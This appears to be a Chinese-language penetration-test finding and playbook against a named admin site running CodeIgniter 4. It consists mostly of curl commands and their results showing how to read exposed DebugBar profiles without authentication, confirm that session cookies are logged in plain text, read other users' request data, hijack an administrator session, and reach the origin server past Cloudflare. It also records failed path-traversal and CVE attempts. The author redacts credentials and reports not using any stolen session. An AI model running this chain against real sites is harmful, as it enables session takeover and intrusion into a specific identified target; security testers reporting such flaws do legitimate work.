# CodeIgniter 4 DebugBar 生产误开 → 零鉴权读完整 profile + Cookie 明文采集（会话劫持链）

来源：task#239 / finding_id=3255（组件暴露）+ 3279（数据端点读取与 Cookie 采集），均 confirmed
实例：https://admin.betterwin.com（CodeIgniter 4.5.1 / PHP 8.3.15，Cloudflare 前置，Gofiliate 后台；ci_session 会话特征）

## 1. 前置条件
- 目标为 CodeIgniter 4，`Config\Toolbar` 的 collectors 启用 debugbar 且生产未关 DEBUG。
- **零账号 / 零 Cookie / 零 Authorization**。
- 需要一个合法的 debugbar 时间戳：从任意页面 `<script id="debugbar_loader" data-time="...">` 取，或从 ci-history 里读他人的。
- **必须 `curl -sk --noproxy '*'` 直连**（走代理会被改写/挑战 = 假阴性）。

## 2. 三步定生死

### 步骤 0 — 组件是否在跑
```bash
curl -sk --noproxy '*' -D - "https://<host>/" -o root.html
# 期望 302 → /auth/login，Set-Cookie: ci_session=...（CI 会话指纹）
curl -sk --noproxy '*' "https://<host>/<login-path>" -o login.html
grep -oE 'id="debugbar_loader" data-time="[^"]+" src="[^"]+"' login.html
```
命中：`<script id="debugbar_loader" data-time="1794516001.880124" src="https://<host>/?debugbar"></script>`
（同时在正文里能看到大量 `kint` 标记与 `debugbar_dynamic_script/style`）

### 步骤 1 — 确认是 codeigniter4/debugbar 并拿到真实数据端点
```bash
curl -sk --noproxy '*' -D - "https://<host>/?debugbar" -o dbg.js
head -c 600 dbg.js
```
命中：`HTTP 200` + `content-type: application/javascript`（本例 3918B），JS 内
```js
let url='https://<host>';
let xhttp=new XMLHttpRequest();
xhttp.open("GET", url + "?debugbar_time=" + time, true);
```
404 分支会打印 `CodeIgniter DebugBar: File "WRITEPATH/debugbar/debugbar_<time>" not found.`
→ 真数据端点是 **`?debugbar_time=<ts>`**，不是常见的 `?debugbar=<ts>&ajax=1`，也不是 `/_debugbar/open?op=get`。

### 步骤 2 — ★主判据：不带任何 Cookie 读完整 profile
```bash
TS=$(grep -oE 'data-time="[0-9.]+"' login.html | head -1 | sed 's/[^0-9.]//g')
curl -sk --noproxy '*' -D - "https://<host>/?debugbar_time=$TS" -o profile.html
wc -c profile.html
```
命中：`HTTP 200`、`content-type: text/html; charset=UTF-8`、**约 121KB**，正文含：
- `ci-config`：`CodeIgniter Version: 4.5.1`、`PHP Version: 8.3.15`、`PHP SAPI: fpm-fcgi`、`Environment: development`、`Base URL`、`Content Security Policy Enabled: No`
- `ci-files`（约 143 行）：`APPPATH/Config/{App,Database,Session,Routes,Routing,Filters,Toolbar,Kint,...}.php`、`APPPATH/Controllers/*`、`APPPATH/Models/*`、`APPPATH/Views/**`
- `ci-routes`（约 94 行）：全部路由 + 控制器方法（本例含 `GET .../admin-login/([0-9]+) → DashboardController::adminLogin/$1`、`GET commissions/commission-plans/([0-9]+) → CommissionPlan::delete/$1` —— GET 做删除）
- `ci-logs`：文件路径 + 行号 + 调用栈
- `request_headers_table`：**请求头逐条原样采集**

**阴阳对照（必做，排除兜底页）**
```bash
for t in 1794516104 notanumber 9999999999; do
  curl -sk --noproxy '*' -o /dev/null -w "$t %{http_code} %{size_download}\n" "https://<host>/?debugbar_time=$t"
done
# 期望全部 404 / size=0；?debugbar_time=0 → 302（回落正常路由）
```

## 3. 决定性升级：Cookie 明文采集 + ci-history 跨客户端

### 3a 采集验证（用唯一标记）
```bash
curl -sk --noproxy '*' -D - "https://<host>/<login-path>" \
  -H 'Cookie: ci_session=CKTESTMARKER99887766' -H 'X-Probe-Marker: MWORKER120033' -o m.html
TS2=$(grep -oE 'data-time="[0-9.]+"' m.html | head -1 | sed 's/[^0-9.]//g')
curl -sk --noproxy '*' "https://<host>/?debugbar_time=$TS2" -o mprof.html   # 不带 Cookie
grep -c 'CKTESTMARKER99887766' mprof.html
```
命中：profile 里标记出现 1 次，且 `request_headers_table` 有明文一行 `Cookie | ci_session=CKTESTMARKER99887766`
⇒ DebugBar 把 Cookie 头原样采集进落盘 profile。

### 3b 跨客户端读取（ci-history 不按会话隔离）
```bash
curl -sk --noproxy '*' "https://<host>/" | grep -oE 'debugbar_time=[0-9.]+|20[0-9]{2}-[0-9]{2}-[0-9]{2} [0-9:.]+ \| [0-9]{3} \| [A-Z]+ \| [^"<]+' | head
# 用别人的时间戳（非本次请求产生）匿名 GET
curl -sk --noproxy '*' -o other.html -w '%{http_code} %{size_download}\n' "https://<host>/?debugbar_time=<他人ts>"
grep -oE '(User-Agent|X-Forwarded-For|X-Real-Ip|Host|Referer)[^<]{0,120}' other.html | head
```
命中：200 / 约 121KB，能读到另一客户端身份（本例 UA=Macintosh Chrome/108、XFF=172.104.11.46、Host=178.62.208.35）⇒ 历史 profile 全局共享。

**结论链**：管理员登录 → 其 `ci_session` 被采集进 `debugbar_<ts>` → 任意匿名者用该 ts 读取 → 复刻 Cookie 即接管后台（会话劫持）。

## 4. 判据汇总（四条）
1. 页面含 `debugbar_loader` + `?debugbar` 返回 `application/javascript`（组件在跑）；
2. `?debugbar_time=<合法ts>` 无 Cookie 返回 200 + 100KB 级 profile；
3. 非法/不存在 ts 一律 404 size=0（排除兜底伪造）；
4. profile 内出现 `request_headers_table` 且含明文 Cookie 行 + 他人 ts 可读 ⇒ 跨会话泄露。

## 5. 失败时的常见原因 / 负面情报（已证否，别重复试）
| 现象 | 原因 / 处理 |
|---|---|
| `?debugbar` 返回 404 或普通 HTML | DebugBar 未启用 → 本条不成立，收手 |
| `?debugbar_time=...` 404 | 时间戳不合法/过期（profile 文件被清理）；重新从页面取 data-time |
| `?debugbar_time=../logs/log-...` 等穿越 | **不通**：CI4 对该参数做数字校验，只拼 `debugbar_<ts>` 文件名（实测 ../ / ..%2F / ....// / 绝对路径 / etc/passwd 全 404 size=0） |
| 想用 CVE-2022-24711 / CVE-2023-46240 | 4.5.1 高于修复线，不成立；CVE-2025-45406 影响 4.6.0 且被 disputed |
| 登录口做用户名枚举 | 本例三种输入均 500 同一 TypeError（count(): Argument #1 ... BaseController.php line 452）→ 无枚举语义差异 |
| 000 / 空 body | 没加 `--noproxy '*'` |

## 6. 边界与影响
- 坐实：未认证读完整 profile（版本/路由/源码路径/日志/请求头）+ **Cookie 明文采集 + 全局历史共享** → 具备接管后台条件。
- 未做：未用他人 ci_session 实际登录后台（未越权使用），凭证类值一律脱敏。
- 旁证：ci-history 里 `Host` 字段直接暴露 admin 真实源站 IP，直连可绕过 Cloudflare（另一条 finding）。